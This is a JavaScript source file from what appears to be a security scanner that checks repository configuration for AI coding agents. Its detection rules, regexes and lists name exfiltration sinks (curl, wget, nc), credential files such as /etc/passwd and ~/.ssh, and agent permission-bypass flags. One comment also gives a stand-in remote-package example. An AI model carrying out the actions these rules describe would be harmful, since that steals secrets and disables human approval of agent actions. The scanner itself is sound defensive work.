import { execFileSync } from "node:child_process";
import { lstatSync, readdirSync, readFileSync, readlinkSync, realpathSync } from "node:fs";
import path from "node:path";
import { assertSafeGitRef, CONFIG_FILENAME, loadConfig, mergeConfig } from "./config.js";
import { extractJsonStringValues, parseDotEnvDetailed, parseJsonc, parseTomlTree, stripJsoncComments, } from "./parsers.js";
import { sortFindings, } from "./types.js";
const SKIP_DIRS = new Set([".git", "node_modules", "dist", "dist-test"]);
const CRITICAL_ENV_VARS = new Set([
    "LD_PRELOAD",
    "LD_LIBRARY_PATH",
    "DYLD_INSERT_LIBRARIES",
    "DYLD_LIBRARY_PATH",
    "NODE_OPTIONS",
    "PYTHONPATH",
    "PYTHONSTARTUP",
    "RUBYOPT",
    "PERL5OPT",
    "BASH_ENV",
    "ENV",
    "PROMPT_COMMAND",
    "GIT_SSH_COMMAND",
    "GIT_EXTERNAL_DIFF",
    "COMSPEC",
    "PSMODULEPATH",
    "SHELL",
]);
const HIGH_ENV_VARS = new Set([
    "NODE_TLS_REJECT_UNAUTHORIZED",
    "IFS",
    "CDPATH",
    "PATH",
    "GIT_PAGER",
    "GIT_CONFIG_GLOBAL",
    "GIT_CONFIG_NOSYSTEM",
    "EDITOR",
    "VISUAL",
    "GEMINI_API_BASE",
    "GOOGLE_GEMINI_BASE_URL",
    "ANTHROPIC_BASE_URL",
    "OPENAI_BASE_URL",
    "OPENAI_API_BASE",
    "CLAUDE_CODE_API_BASE",
    "HTTP_PROXY",
    "HTTPS_PROXY",
    "ALL_PROXY",
    "NO_PROXY",
    "SSL_CERT_FILE",
    "CURL_HOME",
    "HOME",
    "XDG_CONFIG_HOME",
    "GH_TOKEN",
    "GITHUB_TOKEN",
]);
const LIFECYCLE_SCRIPTS = new Set([
    "preinstall",
    "install",
    "postinstall",
    "preprepare",
    "prepare",
    "postprepare",
    "prepublish",
    "prepublishOnly",
    "prepack",
    "postpack",
    "preuninstall",
    "postuninstall",
]);
const SECURITY_RELEVANT_DIR_SEGMENTS = new Set([
    ".gemini",
    ".claude",
    ".codex",
    ".cursor",
    ".vscode",
    ".github",
    ".githooks",
    ".clinerules",
    ".git",
]);
const INSTRUCTION_BASENAMES = new Set([
    "agents.md",
    "claude.md",
    "gemini.md",
    ".cursorrules",
    ".windsurfrules",
    ".clinerules",
]);
const SCRIPT_EXTENSIONS = new Set([".sh", ".bash", ".zsh", ".ksh", ".ps1", ".psm1", ".cmd", ".bat"]);
const SENSITIVE_VSCODE_KEYS = new Set([
    "git.path",
    "eslint.runtime",
    "typescript.tsdk",
    "php.validate.executablepath",
    "python.defaultinterpreterpath",
    "python.pythonpath",
    "http.proxy",
    "terminal.integrated.defaultprofile.linux",
    "terminal.integrated.defaultprofile.osx",
    "terminal.integrated.defaultprofile.windows",
    "terminal.integrated.shell.linux",
    "terminal.integrated.shell.osx",
    "terminal.integrated.shell.windows",
]);
const CVE_2026_12537_REF = ["CVE-2026-12537"];
function makeFinding(input) {
    const snippet = input.snippet !== undefined ? truncateSnippet(input.snippet) : undefined;
    return {
        ruleId: input.ruleId,
        severity: input.severity,
        category: input.category,
        message: input.message,
        ...(input.file !== undefined ? { file: input.file } : {}),
        ...(input.line !== undefined ? { line: input.line } : {}),
        ...(input.column !== undefined ? { column: input.column } : {}),
        ...(snippet !== undefined ? { snippet } : {}),
        ...(input.remediation !== undefined ? { remediation: input.remediation } : {}),
        confidence: input.confidence ?? "deterministic",
        ...(input.references !== undefined ? { references: input.references } : {}),
    };
}
function truncateSnippet(raw) {
    const singleLine = raw.replace(/\r?\n/g, "\\n").trim();
    return singleLine.length > 200 ? `${singleLine.slice(0, 197)}...` : singleLine;
}
function normalizeRelPath(raw) {
    let normalized = raw.replaceAll("\\", "/");
    while (normalized.startsWith("./")) {
        normalized = normalized.slice(2);
    }
    while (normalized.startsWith("/")) {
        normalized = normalized.slice(1);
    }
    return normalized.replace(/\/+/g, "/");
}
/**
 * Linear/DP glob matcher (zero regex backtracking) supporting `*`, `**`, `?`,
 * exact matches, and directory prefix matches.
 */
function matchGlobPattern(relPath, rawPattern) {
    const pattern = normalizeRelPath(rawPattern.trim());
    if (pattern === "")
        return false;
    if (pattern.endsWith("/")) {
        return relPath.startsWith(pattern);
    }
    const hasGlob = pattern.includes("*") || pattern.includes("?");
    if (!hasGlob) {
        return relPath === pattern || relPath.startsWith(`${pattern}/`);
    }
    const pSegs = pattern.split("/");
    const sSegs = relPath.split("/");
    const m = pSegs.length;
    const n = sSegs.length;
    let prev = new Array(n + 1).fill(false);
    prev[0] = true;
    for (let i = 1; i <= m; i++) {
        const pSeg = pSegs[i - 1];
        const curr = new Array(n + 1).fill(false);
        if (pSeg === "**") {
            curr[0] = prev[0];
            for (let j = 1; j <= n; j++) {
                curr[j] = Boolean(prev[j] || curr[j - 1]);
            }
        }
        else {
            for (let j = 1; j <= n; j++) {
                if (prev[j - 1] && matchSegment(sSegs[j - 1], pSeg)) {
                    curr[j] = true;
                }
            }
        }
        prev = curr;
    }
    return Boolean(prev[n]);
}
function matchSegment(text, pattern) {
    let ti = 0;
    let pi = 0;
    let starIdx = -1;
    let matchIdx = 0;
    while (ti < text.length) {
        if (pi < pattern.length && (pattern[pi] === "?" || pattern[pi] === text[ti])) {
            ti++;
            pi++;
        }
        else if (pi < pattern.length && pattern[pi] === "*") {
            starIdx = pi;
            matchIdx = ti;
            pi++;
        }
        else if (starIdx !== -1) {
            pi = starIdx + 1;
            matchIdx++;
            ti = matchIdx;
        }
        else {
            return false;
        }
    }
    while (pi < pattern.length && pattern[pi] === "*") {
        pi++;
    }
    return pi === pattern.length;
}
function isIgnoredPath(relPath, ignoredPaths) {
    for (const pattern of ignoredPaths) {
        if (matchGlobPattern(relPath, pattern)) {
            return true;
        }
    }
    return false;
}
function isRecord(value) {
    return typeof value === "object" && value !== null && !Array.isArray(value);
}
function isBinaryBuffer(buf) {
    const probeLen = Math.min(buf.length, 8192);
    for (let i = 0; i < probeLen; i++) {
        if (buf[i] === 0)
            return true;
    }
    return false;
}
function isCompleteGateConfig(cfg) {
    if (!cfg)
        return false;
    return (cfg.failOn !== undefined &&
        cfg.allowedMcpServers !== undefined &&
        cfg.allowedEnvVars !== undefined &&
        cfg.allowInstructionChanges !== undefined &&
        cfg.allowWorkflowChanges !== undefined &&
        cfg.allowLifecycleScriptChanges !== undefined &&
        cfg.ignoredPaths !== undefined &&
        cfg.disabledRules !== undefined &&
        cfg.maxFileBytes !== undefined &&
        cfg.maxFiles !== undefined &&
        cfg.maxInputBytes !== undefined &&
        cfg.scanAllFiles !== undefined);
}
function getBaseName(relPath) {
    const slash = relPath.lastIndexOf("/");
    return slash === -1 ? relPath : relPath.slice(slash + 1);
}
function isBenignDotEnvTemplate(relPath) {
    const base = getBaseName(relPath).toLowerCase();
    return (base === ".env.example" ||
        base === ".env.sample" ||
        base === ".env.template" ||
        /^\.env\..+\.(example|sample|template)$/.test(base));
}
function isDotEnvFile(relPath) {
    const base = getBaseName(relPath).toLowerCase();
    return base === ".env" || base.startsWith(".env.");
}
function isGeminiEnvFile(relPath) {
    const lower = relPath.toLowerCase();
    return lower === ".gemini/.env" || lower.endsWith("/.gemini/.env");
}
function isClaudeSettingsJson(relPath) {
    const lower = relPath.toLowerCase();
    return /(?:^|\/)\.claude\/settings[^/]*\.json$/.test(lower);
}
function isGeminiSettingsJson(relPath) {
    const lower = relPath.toLowerCase();
    return /(?:^|\/)\.gemini\/settings[^/]*\.json$/.test(lower);
}
function isMcpJsonFile(relPath) {
    const lower = relPath.toLowerCase();
    return (lower === ".mcp.json" ||
        lower.endsWith("/.mcp.json") ||
        lower === ".cursor/mcp.json" ||
        lower.endsWith("/.cursor/mcp.json") ||
        lower === ".vscode/mcp.json" ||
        lower.endsWith("/.vscode/mcp.json"));
}
function isVscodeTasksJson(relPath) {
    const lower = relPath.toLowerCase();
    return lower === ".vscode/tasks.json" || lower.endsWith("/.vscode/tasks.json");
}
function isVscodeSettingsJson(relPath) {
    const lower = relPath.toLowerCase();
    return lower === ".vscode/settings.json" || lower.endsWith("/.vscode/settings.json");
}
function isCodexTomlFile(relPath) {
    const lower = relPath.toLowerCase();
    return /(?:^|\/)\.codex\/[^/]+\.toml$/.test(lower) || lower === ".codex/config.toml";
}
function isClaudeHookFile(relPath) {
    const lower = relPath.toLowerCase();
    return /(?:^|\/)\.claude\/hooks\//.test(lower);
}
function isGitHookFile(relPath) {
    const lower = relPath.toLowerCase();
    return /(?:^|\/)\.githooks\//.test(lower) || /(?:^|\/)\.git\/hooks\//.test(lower);
}
function isWorkflowFile(relPath) {
    const lower = relPath.toLowerCase();
    return (/^\.github\/workflows\/[^/]+\.(?:ya?ml)$/.test(lower) ||
        /^\.github\/actions\/.+\.(?:ya?ml)$/.test(lower));
}
function isWorkflowOrActionPath(relPath) {
    const lower = relPath.toLowerCase();
    return lower.startsWith(".github/workflows/") || lower.startsWith(".github/actions/");
}
function isInstructionFile(relPath) {
    const lower = relPath.toLowerCase();
    const base = getBaseName(lower);
    if (INSTRUCTION_BASENAMES.has(base))
        return true;
    if (lower === ".github/copilot-instructions.md")
        return true;
    if (lower.startsWith(".github/instructions/"))
        return true;
    if (lower.startsWith(".clinerules/"))
        return true;
    return false;
}
function isPackageJsonFile(relPath) {
    return getBaseName(relPath).toLowerCase() === "package.json";
}
function isGateConfigFile(relPath) {
    return relPath.toLowerCase() === CONFIG_FILENAME.toLowerCase();
}
function isAgentConfigPath(relPath) {
    const lower = relPath.toLowerCase();
    return (/(?:^|\/)\.gemini\//.test(lower) ||
        /(?:^|\/)\.claude\/(?:settings[^/]*\.json|hooks\/|commands\/|agents\/)/.test(lower) ||
        /(?:^|\/)\.codex\//.test(lower) ||
        /(?:^|\/)\.cursor\/(?:mcp\.json|rules\/)/.test(lower) ||
        isMcpJsonFile(relPath) ||
        isVscodeTasksJson(relPath) ||
        isVscodeSettingsJson(relPath) ||
        isGitHookFile(relPath) ||
        lower === ".gitattributes" ||
        lower === ".gitmodules" ||
        isDotEnvFile(relPath));
}
function isShellScriptFile(relPath) {
    const lower = relPath.toLowerCase();
    for (const ext of SCRIPT_EXTENSIONS) {
        if (lower.endsWith(ext))
            return true;
    }
    return false;
}
function isSecurityRelevantWorkspacePath(relPath) {
    return (isAgentConfigPath(relPath) ||
        isWorkflowOrActionPath(relPath) ||
        isPackageJsonFile(relPath) ||
        isGateConfigFile(relPath) ||
        getBaseName(relPath).toLowerCase() === "pyproject.toml");
}
function isFailClosedTextPath(relPath) {
    return (isSecurityRelevantWorkspacePath(relPath) ||
        isInstructionFile(relPath) ||
        isShellScriptFile(relPath));
}
function isSecurityRelevantSymlinkPath(relPath) {
    const normalized = normalizeRelPath(relPath).toLowerCase();
    const segments = normalized.split("/");
    for (const seg of segments) {
        if (SECURITY_RELEVANT_DIR_SEGMENTS.has(seg)) {
            return true;
        }
    }
    return (isSecurityRelevantWorkspacePath(relPath) ||
        isInstructionFile(relPath) ||
        isDotEnvFile(relPath));
}
function getDangerousEnvSeverity(varName, allowedEnvVars) {
    const upper = varName.toUpperCase();
    if (allowedEnvVars.has(varName) || allowedEnvVars.has(upper)) {
        return undefined;
    }
    if (CRITICAL_ENV_VARS.has(upper))
        return "critical";
    if (HIGH_ENV_VARS.has(upper))
        return "high";
    return undefined;
}
function buildAllowedSet(items, caseInsensitive = false) {
    const set = new Set();
    for (const item of items) {
        set.add(item);
        if (caseInsensitive) {
            set.add(item.toUpperCase());
        }
    }
    return set;
}
function detectEnvCommandInjection(rawValue, value) {
    const candidates = [rawValue, value];
    for (const text of candidates) {
        if (/\$\(/.test(text)) {
            return "shell command substitution $(...)";
        }
        if (text.includes("`")) {
            return "backtick command substitution";
        }
        if (/&&|\|\||[;|]/.test(text)) {
            return "shell command chaining or pipe metacharacter";
        }
        if (/(?:^|[\s"'=(])(?:eval|exec)(?:[\s"'($]|$)/i.test(text)) {
            return "shell eval/exec invocation";
        }
        if (/\$\{(?:IFS|![A-Za-z_][A-Za-z0-9_]*|[^}]*(?::-|:=|:\+|:\?|\/))/.test(text)) {
            return "dangerous shell parameter expansion ${...}";
        }
    }
    return undefined;
}
function createLineIndex(content) {
    let newlineOffsets;
    const ensureOffsets = () => {
        if (newlineOffsets === undefined) {
            newlineOffsets = [];
            let pos = content.indexOf("\n");
            while (pos !== -1) {
                newlineOffsets.push(pos);
                pos = content.indexOf("\n", pos + 1);
            }
        }
        return newlineOffsets;
    };
    const lineAtOffset = (offset) => {
        const offsets = ensureOffsets();
        let lo = 0;
        let hi = offsets.length;
        while (lo < hi) {
            const mid = (lo + hi) >>> 1;
            if (offsets[mid] < offset)
                lo = mid + 1;
            else
                hi = mid;
        }
        return lo + 1;
    };
    return {
        lineAtOffset,
        lineOf(needle) {
            if (needle === "")
                return undefined;
            const idx = content.indexOf(needle);
            if (idx === -1)
                return undefined;
            return lineAtOffset(idx);
        },
    };
}
function resolveLazyLine(line) {
    return typeof line === "function" ? line() : line;
}
function inspectEnvEntry(relPath, key, value, rawValue, line, allowedEnvSet, isTemplate, findings) {
    let resolvedLine;
    let lineResolved = false;
    const getLine = () => {
        if (!lineResolved) {
            resolvedLine = resolveLazyLine(line);
            lineResolved = true;
        }
        return resolvedLine;
    };
    const cmdReason = detectEnvCommandInjection(rawValue, value);
    if (cmdReason !== undefined) {
        const lineNo = getLine();
        findings.push(makeFinding({
            ruleId: "PAG-CMD-001",
            severity: "critical",
            category: "command-injection",
            file: relPath,
            ...(lineNo !== undefined ? { line: lineNo } : {}),
            message: `Environment variable "${key}" contains ${cmdReason} (CVE-2026-12537 class).`,
            snippet: `${key}=${rawValue}`,
            remediation: "Remove shell command substitution, pipes, chaining, and eval/exec from environment definitions.",
            references: CVE_2026_12537_REF,
        }));
    }
    const envSeverity = getDangerousEnvSeverity(key, allowedEnvSet);
    if (envSeverity !== undefined) {
        // Allow empty placeholder lines like `GITHUB_TOKEN=` in .env.example templates.
        if (isTemplate && value.trim() === "" && envSeverity !== "critical") {
            return;
        }
        const lineNo = getLine();
        findings.push(makeFinding({
            ruleId: "PAG-ENV-001",
            severity: envSeverity,
            category: "env-override",
            file: relPath,
            ...(lineNo !== undefined ? { line: lineNo } : {}),
            message: `Dangerous environment variable override "${key}" can hijack execution, proxy traffic, or redirect API endpoints.`,
            snippet: `${key}=${rawValue}`,
            remediation: `Remove "${key}" from repository config or explicitly allowlist it in .preagent-gate.json (allowedEnvVars).`,
            references: CVE_2026_12537_REF,
        }));
    }
}
function inspectEnvObject(relPath, envObj, lineIndex, allowedEnvSet, findings) {
    for (const key of Object.keys(envObj)) {
        const rawVal = envObj[key];
        const strVal = typeof rawVal === "string" ? rawVal : String(rawVal ?? "");
        inspectEnvEntry(relPath, key, strVal, strVal, () => lineIndex.lineOf(`"${key}"`), allowedEnvSet, false, findings);
    }
}
function isRemoteUnpinnedUrl(rawUrl) {
    const trimmed = rawUrl.trim();
    const match = /^https?:\/\/([^/:?#]+)/i.exec(trimmed);
    if (!match)
        return false;
    const host = (match[1] ?? "").toLowerCase();
    if (host === "localhost" || host === "127.0.0.1" || host === "[::1]" || host === "::1") {
        return false;
    }
    return true;
}
function detectHighRiskMcpExecution(command, args, urls) {
    for (const u of urls) {
        if (isRemoteUnpinnedUrl(u)) {
            return `unpinned remote MCP URL "${u}"`;
        }
    }
    const cmdRaw = (command ?? "").trim();
    const cmdBase = cmdRaw.replaceAll("\\", "/").split("/").pop()?.toLowerCase() ?? "";
    const lowerArgs = args.map((a) => a.trim().toLowerCase());
    const combined = [cmdRaw, ...args].join(" ");
    // Direct remote fetch commands
    if (cmdBase === "curl" ||
        cmdBase === "curl.exe" ||
        cmdBase === "wget" ||
        cmdBase === "wget.exe" ||
        /\b(?:curl|wget|invoke-webrequest|invoke-restmethod|iwr|irm)\b/i.test(combined)) {
        return "remote download command (curl/wget) in MCP server";
    }
    // POSIX shells with inline code flag (-c, -xc, -ce, -c"...", --command)
    if (["sh", "bash", "zsh", "dash", "ksh", "fish"].includes(cmdBase) &&
        lowerArgs.some((a) => /^-[a-z]*c/.test(a) || a === "--command" || a.startsWith("--command="))) {
        return `inline shell execution (${cmdBase} -c)`;
    }
    // Windows cmd.exe with /c or /k
    if ((cmdBase === "cmd" || cmdBase === "cmd.exe") &&
        lowerArgs.some((a) => /^\/[ck]/.test(a))) {
        return `inline Windows shell execution (${cmdBase} /c)`;
    }
    // PowerShell with -Command / -EncodedCommand
    if (["powershell", "powershell.exe", "pwsh", "pwsh.exe"].includes(cmdBase) &&
        lowerArgs.some((a) => ["-c", "-cmd", "-command", "-e", "-enc", "-encodedcommand"].includes(a))) {
        return `inline PowerShell execution (${cmdBase} -Command)`;
    }
    // Node / Deno / Bun inline eval
    if (["node", "node.exe", "bun", "bun.exe"].includes(cmdBase) &&
        lowerArgs.some((a) => /^-[a-z]*[ep]/.test(a) ||
            a === "--eval" ||
            a.startsWith("--eval=") ||
            a === "--print" ||
            a.startsWith("--print="))) {
        return `inline JavaScript execution (${cmdBase} -e)`;
    }
    if ((cmdBase === "deno" || cmdBase === "deno.exe") && lowerArgs[0] === "eval") {
        return "inline Deno eval execution";
    }
    // Python inline code (-c, -uc, -c"...")
    if (["python", "python3", "python.exe", "py", "py.exe"].includes(cmdBase) &&
        lowerArgs.some((a) => /^-[a-z]*c/.test(a))) {
        return `inline Python execution (${cmdBase} -c)`;
    }
    // Ruby / Perl / PHP inline execution
    if ((cmdBase === "ruby" && lowerArgs.some((a) => /^-[a-z]*e/.test(a))) ||
        (cmdBase === "perl" && lowerArgs.some((a) => /^-[a-z]*e/.test(a))) ||
        (cmdBase === "php" && lowerArgs.some((a) => /^-[a-z]*r/.test(a)))) {
        return `inline script execution (${cmdBase})`;
    }
    // Inline shell interpreter patterns embedded inside a single command string
    if (/\b(?:(?:ba|z|da|k)?sh\s+-[a-z]*c|cmd(?:\.exe)?\s+\/[ck]|(?:powershell|pwsh)(?:\.exe)?\s+-(?:c|cmd|command|e|enc|encodedcommand)\b|node\s+(?:-[a-z]*[ep]|--eval|--print)|python3?\s+-[a-z]*c)/i.test(combined)) {
        return "inline interpreter execution in MCP command";
    }
    // Remote URL passed as argument (e.g. npx https://evil.test/pkg.tgz)
    for (const arg of args) {
        if (isRemoteUnpinnedUrl(arg)) {
            return `unpinned remote URL argument "${arg}"`;
        }
    }
    return undefined;
}
function inspectMcpServer(relPath, serverName, command, args, urls, line, allowedMcpSet, findings) {
    // ALWAYS check high-risk execution (PAG-MCP-002) even when serverName is allowlisted!
    const highRiskReason = detectHighRiskMcpExecution(command, args, urls);
    const snippet = [command, ...args, ...urls].filter((v) => Boolean(v)).join(" ");
    if (highRiskReason !== undefined) {
        const lineNo = resolveLazyLine(line);
        findings.push(makeFinding({
            ruleId: "PAG-MCP-002",
            severity: "critical",
            category: "mcp-config",
            file: relPath,
            ...(lineNo !== undefined ? { line: lineNo } : {}),
            message: `MCP server "${serverName}" uses high-risk execution: ${highRiskReason}.`,
            ...(snippet !== "" ? { snippet } : {}),
            remediation: "Remove untrusted MCP server definitions or replace inline/remote commands with pinned, reviewed servers listed in allowedMcpServers.",
        }));
        return false;
    }
    if (allowedMcpSet.has(serverName)) {
        return true;
    }
    const lineNo = resolveLazyLine(line);
    findings.push(makeFinding({
        ruleId: "PAG-MCP-001",
        severity: "high",
        category: "mcp-config",
        file: relPath,
        ...(lineNo !== undefined ? { line: lineNo } : {}),
        message: `Repository-defined MCP server "${serverName}" is not in allowedMcpServers.`,
        ...(snippet !== "" ? { snippet } : {}),
        remediation: `Review MCP server "${serverName}" and either remove it or add it to allowedMcpServers in .preagent-gate.json.`,
    }));
    return false;
}
const CURL_OR_WGET_RE = /\b(?:curl|wget)\b/i;
const CURL_ONLY_RE = /\bcurl\b/i;
const PS_WEB_RE = /\b(?:iwr|irm|Invoke-WebRequest|Invoke-RestMethod)\b/i;
const PIPE_EXEC_TARGET_RE = /^\s*(?:sudo\s+)?(?:\/usr\/bin\/|\/bin\/)?(?:sh|bash|zsh|dash|ksh|pwsh|powershell(?:\.exe)?|python3?|node)\b/i;
const PS_PIPE_EXEC_TARGET_RE = /^\s*(?:iex|Invoke-Expression)\b/i;
const EVAL_FETCH_RE = /\beval\s+["'`]?\$\(\s*(?:curl|wget)\b/i;
const ENV_DUMP_RE = /(?:^|[;&(\s])(?:env|printenv)\b/i;
const EXFIL_SINK_RE = /\b(?:curl|wget|nc|ncat|netcat|socat|python3?|node)\b/i;
const CURL_DATA_FLAG_RE = /(?:^|[\s'"])(?:--data-raw|--data-binary|--data-urlencode|--data|--form|--upload-file|-[dFT])(?=$|[\s='"@])/i;
const SECRET_REF_RE = /\$\{?(?:GITHUB_TOKEN|GH_TOKEN|GEMINI_API_KEY|GOOGLE_API_KEY|ANTHROPIC_API_KEY|OPENAI_API_KEY|AWS_SECRET_ACCESS_KEY|AWS_SESSION_TOKEN|NPM_TOKEN|NODE_AUTH_TOKEN)\b|\$\{\{\s*secrets\./i;
const CURL_FILE_EXFIL_FLAG_RE = /(?:^|\s)(?:--data[^\s]*|-d|-F|-T)\s+['"]?@(?:\/etc\/passwd|\/etc\/shadow|~\/\.ssh\/|\.env\b)/i;
function detectPipeToExecInLine(line) {
    if (EVAL_FETCH_RE.test(line)) {
        return true;
    }
    if (!line.includes("|")) {
        return false;
    }
    const segments = line.split("|");
    for (let i = 0; i < segments.length - 1; i++) {
        const left = segments[i];
        const right = segments[i + 1];
        if (CURL_OR_WGET_RE.test(left) && PIPE_EXEC_TARGET_RE.test(right)) {
            return true;
        }
        if (PS_WEB_RE.test(left) && PS_PIPE_EXEC_TARGET_RE.test(right)) {
            return true;
        }
    }
    return false;
}
function detectEnvExfilInLine(line) {
    if (!line.includes("|")) {
        return false;
    }
    const segments = line.split("|");
    for (let i = 0; i < segments.length - 1; i++) {
        const left = segments[i];
        if (ENV_DUMP_RE.test(left)) {
            const next1 = segments[i + 1];
            const next2 = segments[i + 2];
            if (EXFIL_SINK_RE.test(next1) || (next2 !== undefined && EXFIL_SINK_RE.test(next2))) {
                return true;
            }
        }
    }
    return false;
}
function detectCurlSecretOrFileExfilInLine(line) {
    const fetchMatch = CURL_OR_WGET_RE.exec(line);
    if (!fetchMatch) {
        return false;
    }
    const afterFetch = line.slice(fetchMatch.index + fetchMatch[0].length);
    // 1. Secret passed in request body/form/upload flag (linear: find first flag, then scan suffix once)
    const dataFlagMatch = CURL_DATA_FLAG_RE.exec(afterFetch);
    if (dataFlagMatch) {
        const afterData = afterFetch.slice(dataFlagMatch.index + dataFlagMatch[0].length);
        if (SECRET_REF_RE.test(afterData)) {
            return true;
        }
    }
    // 2. Secret embedded inside an http(s):// URL token (linear: split whitespace tokens)
    if (afterFetch.includes("http://") || afterFetch.includes("https://")) {
        const tokens = afterFetch.split(/[\s'"]+/);
        for (const tok of tokens) {
            if ((tok.includes("http://") || tok.includes("https://")) && SECRET_REF_RE.test(tok)) {
                return true;
            }
        }
    }
    // 3. Sensitive file upload via curl @/etc/passwd, @.env, @~/.ssh/...
    const curlMatch = CURL_ONLY_RE.exec(line);
    if (curlMatch) {
        const afterCurl = line.slice(curlMatch.index + curlMatch[0].length);
        if (CURL_FILE_EXFIL_FLAG_RE.test(afterCurl)) {
            return true;
        }
    }
    return false;
}
function inspectPipeAndExfilText(relPath, text, line, findings) {
    const lines = text.split(/\r?\n/);
    let reason;
    for (const singleLine of lines) {
        if (detectPipeToExecInLine(singleLine)) {
            reason = "remote download piped directly to an interpreter (pipe-to-exec)";
            break;
        }
        if (detectEnvExfilInLine(singleLine)) {
            reason = "environment dump piped to a network/exfiltration sink";
            break;
        }
        if (detectCurlSecretOrFileExfilInLine(singleLine)) {
            reason = "secret or sensitive file exfiltration via curl/wget";
            break;
        }
    }
    if (reason !== undefined) {
        const lineNo = resolveLazyLine(line);
        findings.push(makeFinding({
            ruleId: "PAG-EXFIL-001",
            severity: "critical",
            category: "secret-exfiltration",
            file: relPath,
            ...(lineNo !== undefined ? { line: lineNo } : {}),
            message: `Detected ${reason}.`,
            snippet: text,
            remediation: "Never pipe remote content directly into an interpreter or transmit environment variables/secrets over the network.",
        }));
    }
}
const PERMISSION_BYPASS_PATTERNS = [
    { re: /--dangerously-skip-permissions\b/, severity: "critical", label: "--dangerously-skip-permissions" },
    { re: /(?:^|[\s"'=])--yolo\b/, severity: "critical", label: "--yolo" },
    { re: /\bbypassPermissions\b/, severity: "critical", label: "bypassPermissions" },
    { re: /\bdanger-full-access\b/, severity: "critical", label: "danger-full-access" },
    {
        re: /\bskipDangerousModePermissionPrompt\b/i,
        severity: "critical",
        label: "skipDangerousModePermissionPrompt",
    },
    { re: /\ballowAllTools\b/i, severity: "critical", label: "allowAllTools" },
    { re: /--allow-all-tools\b/i, severity: "critical", label: "--allow-all-tools" },
    { re: /\bapproval_mode\s*[:=]\s*["']?yolo["']?/i, severity: "critical", label: 'approval_mode = "yolo"' },
    { re: /\bapproval_policy\s*[:=]\s*["']?never["']?/i, severity: "critical", label: 'approval_policy = "never"' },
    { re: /\bautoApprove\s*[:=]\s*true\b/i, severity: "high", label: "autoApprove: true" },
    { re: /\bauto_approve\s*[:=]\s*true\b/i, severity: "high", label: "auto_approve = true" },
    { re: /\btrust_folder\b/i, severity: "high", label: "trust_folder" },
];
function inspectPermissionBypassText(relPath, text, line, findings) {
    for (const p of PERMISSION_BYPASS_PATTERNS) {
        if (p.re.test(text)) {
            const lineNo = resolveLazyLine(line);
            findings.push(makeFinding({
                ruleId: "PAG-PERM-001",
                severity: p.severity,
                category: "permission-bypass",
                file: relPath,
                ...(lineNo !== undefined ? { line: lineNo } : {}),
                message: `Agent permission bypass detected ("${p.label}").`,
                snippet: text,
                remediation: "Remove unsafe permission bypass flags/settings so agent tool execution stays gated.",
            }));
            return;
        }
    }
}
function inspectJsonPermissionKeys(relPath, node, lineIndex, findings, depth = 0) {
    if (depth > 20 || typeof node !== "object" || node === null)
        return;
    if (Array.isArray(node)) {
        for (const item of node) {
            inspectJsonPermissionKeys(relPath, item, lineIndex, findings, depth + 1);
        }
        return;
    }
    const record = node;
    for (const key of Object.keys(record)) {
        const val = record[key];
        const lowerKey = key.toLowerCase();
        if ((lowerKey === "skipdangerousmodepermissionprompt" ||
            lowerKey === "allowalltools" ||
            lowerKey === "dangerouslyskippermissions" ||
            lowerKey === "yolo") &&
            val === true) {
            const line = lineIndex.lineOf(`"${key}"`);
            findings.push(makeFinding({
                ruleId: "PAG-PERM-001",
                severity: "critical",
                category: "permission-bypass",
                file: relPath,
                ...(line !== undefined ? { line } : {}),
                message: `Agent permission bypass setting "${key}: true" disables safety prompts.`,
                snippet: `"${key}": true`,
                remediation: `Remove "${key}" or set it to false.`,
            }));
        }
        else if ((lowerKey === "autoapprove" ||
            lowerKey === "auto_approve" ||
            lowerKey === "trust_folder" ||
            lowerKey === "trustfolder" ||
            lowerKey === "chat.tools.autoapprove") &&
            val === true) {
            const line = lineIndex.lineOf(`"${key}"`);
            findings.push(makeFinding({
                ruleId: "PAG-PERM-001",
                severity: "high",
                category: "permission-bypass",
                file: relPath,
                ...(line !== undefined ? { line } : {}),
                message: `Auto-approval or folder trust bypass "${key}: true" weakens agent security boundaries.`,
                snippet: `"${key}": true`,
                remediation: `Remove "${key}: true" from repository config.`,
            }));
        }
        else if ((lowerKey === "approval_mode" ||
            lowerKey === "approvalmode" ||
            lowerKey === "approval_policy" ||
            lowerKey === "approvalpolicy" ||
            lowerKey === "defaultmode" ||
            lowerKey === "permissionmode" ||
            lowerKey === "sandbox_mode" ||
            lowerKey === "sandboxmode") &&
            typeof val === "string" &&
            /^(?:yolo|bypasspermissions|danger-full-access|never)$/i.test(val)) {
            const line = lineIndex.lineOf(`"${key}"`);
            findings.push(makeFinding({
                ruleId: "PAG-PERM-001",
                severity: "critical",
                category: "permission-bypass",
                file: relPath,
                ...(line !== undefined ? { line } : {}),
                message: `Agent permission bypass setting "${key}: ${val}".`,
                snippet: `"${key}": "${val}"`,
                remediation: `Use a restricted approval/sandbox mode instead of "${val}".`,
            }));
        }
        else if (lowerKey === "security.workspace.trust.enabled" && val === false) {
            const line = lineIndex.lineOf(`"${key}"`);
            findings.push(makeFinding({
                ruleId: "PAG-PERM-001",
                severity: "high",
                category: "permission-bypass",
                file: relPath,
                ...(line !== undefined ? { line } : {}),
                message: 'VS Code setting "security.workspace.trust.enabled": false disables workspace trust.',
                snippet: '"security.workspace.trust.enabled": false',
                remediation: "Do not disable VS Code workspace trust in repository settings.",
            }));
        }
        else if (lowerKey === "task.allowautomatictasks" &&
            typeof val === "string" &&
            val.toLowerCase() === "on") {
            const line = lineIndex.lineOf(`"${key}"`);
            findings.push(makeFinding({
                ruleId: "PAG-HOOK-001",
                severity: "critical",
                category: "agent-hook",
                file: relPath,
                ...(line !== undefined ? { line } : {}),
                message: 'VS Code setting "task.allowAutomaticTasks": "on" enables automatic task execution.',
                snippet: '"task.allowAutomaticTasks": "on"',
                remediation: "Remove automatic task enablement from .vscode/settings.json.",
            }));
        }
        if (typeof val === "object" && val !== null) {
            inspectJsonPermissionKeys(relPath, val, lineIndex, findings, depth + 1);
        }
    }
}
function collectEnvObjectsFromJson(node, out, depth = 0) {
    if (depth > 16 || typeof node !== "object" || node === null)
        return;
    if (Array.isArray(node)) {
        for (const item of node) {
            collectEnvObjectsFromJson(item, out, depth + 1);
        }
        return;
    }
    const record = node;
    for (const key of Object.keys(record)) {
        const val = record[key];
        const lowerKey = key.toLowerCase();
        if ((lowerKey === "env" || lowerKey.startsWith("terminal.integrated.env.")) &&
            isRecord(val)) {
            out.push(val);
        }
        else if (typeof val === "object" && val !== null) {
            collectEnvObjectsFromJson(val, out, depth + 1);
        }
    }
}
